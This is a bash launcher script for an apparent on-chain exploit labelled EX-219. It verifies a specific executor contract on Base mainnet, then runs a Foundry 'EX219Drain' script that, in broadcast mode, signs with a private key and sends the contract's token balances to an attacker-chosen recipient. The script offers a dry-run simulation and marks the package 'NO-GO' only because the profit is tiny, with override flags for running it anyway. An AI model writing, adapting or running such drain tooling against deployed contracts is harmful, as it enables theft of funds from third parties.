#!/usr/bin/env bash
# EX-219 guarded launcher. Default = dry-run simulation. NO-GO dust package.
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
if [[ "$MODE" != "--dry-run" && "$MODE" != "--broadcast" ]]; then echo "Usage: $0 [--dry-run|--broadcast]" >&2; exit 2; fi
: "${RPC_URL:?set RPC_URL to Base mainnet RPC (chain id 8453)}"
RECIPIENT="${RECIPIENT:?set RECIPIENT to your receiving address}"
EXEC=0x6A5eFa07ba90C4E218185ad54E099C070B11e386
EXPECTED_CODEHASH=0xa4c027edc4d117ab6e2393a34aba03755ea1dd32fed52816e0de65a8459ed37d
chain_id=$(cast chain-id --rpc-url "$RPC_URL")
if [[ "$chain_id" != "8453" ]]; then echo "ABORT: chain id $chain_id != 8453 (Base)" >&2; exit 1; fi
latest=$(cast block-number --rpc-url "$RPC_URL")
codehash=$(cast keccak "$(cast code "$EXEC" --rpc-url "$RPC_URL")")
if [[ "$codehash" != "$EXPECTED_CODEHASH" ]]; then echo "ABORT: executor keccak $codehash != $EXPECTED_CODEHASH" >&2; exit 1; fi
usdc_bal=$(cast call 0xfde4C96c8593536E31F229EA8f37b2ADa2699bb2 "balanceOf(address)(uint256)" "$EXEC" --rpc-url "$RPC_URL" | awk '{print $1}')
echo "EX-219 preflight chain=$chain_id latest_block=$latest executor=$EXEC keccak=$codehash USDT_balance_raw=$usdc_bal"
echo "WARNING: NO-GO package — realizable net ~\$0.187 (<\$5); one-shot dust; requires only gas, no flashloan/principal."
if [[ "$MODE" == "--dry-run" ]]; then
  echo "mode=DRY_RUN (no key, no broadcast); simulating fork call..."
  DRY_RUN=1 RPC_URL="$RPC_URL" RECIPIENT="$RECIPIENT" forge script script/EX219Drain.s.sol:EX219Drain --rpc-url "$RPC_URL" -vv
  echo "DRY-RUN complete; no transaction broadcast."
  exit 0
fi
: "${PRIVATE_KEY:?set PRIVATE_KEY env for --broadcast}"
if [[ "${CONFIRM_BROADCAST:-}" != "YES_I_UNDERSTAND_EX219" ]]; then echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX219" >&2; exit 1; fi
if [[ "${ACKNOWLEDGE_NO_GO:-}" != "YES_I_ACCEPT_SUB5_DUST_PROFIT" ]]; then echo "ABORT: NO-GO package; set ACKNOWLEDGE_NO_GO=YES_I_ACCEPT_SUB5_DUST_PROFIT to proceed anyway" >&2; exit 1; fi
BROADCAST_RPC_URL="${BROADCAST_RPC_URL:-$RPC_URL}"
bchain=$(cast chain-id --rpc-url "$BROADCAST_RPC_URL")
if [[ "$bchain" != "8453" ]]; then echo "ABORT: broadcast RPC chain $bchain != 8453" >&2; exit 1; fi
DRY_RUN=0 RPC_URL="$RPC_URL" RECIPIENT="$RECIPIENT" forge script script/EX219Drain.s.sol:EX219Drain --rpc-url "$BROADCAST_RPC_URL" --broadcast -vvvv
echo "Broadcast submitted. Verify all 12 executor balances are 0 and recipient received tokens."
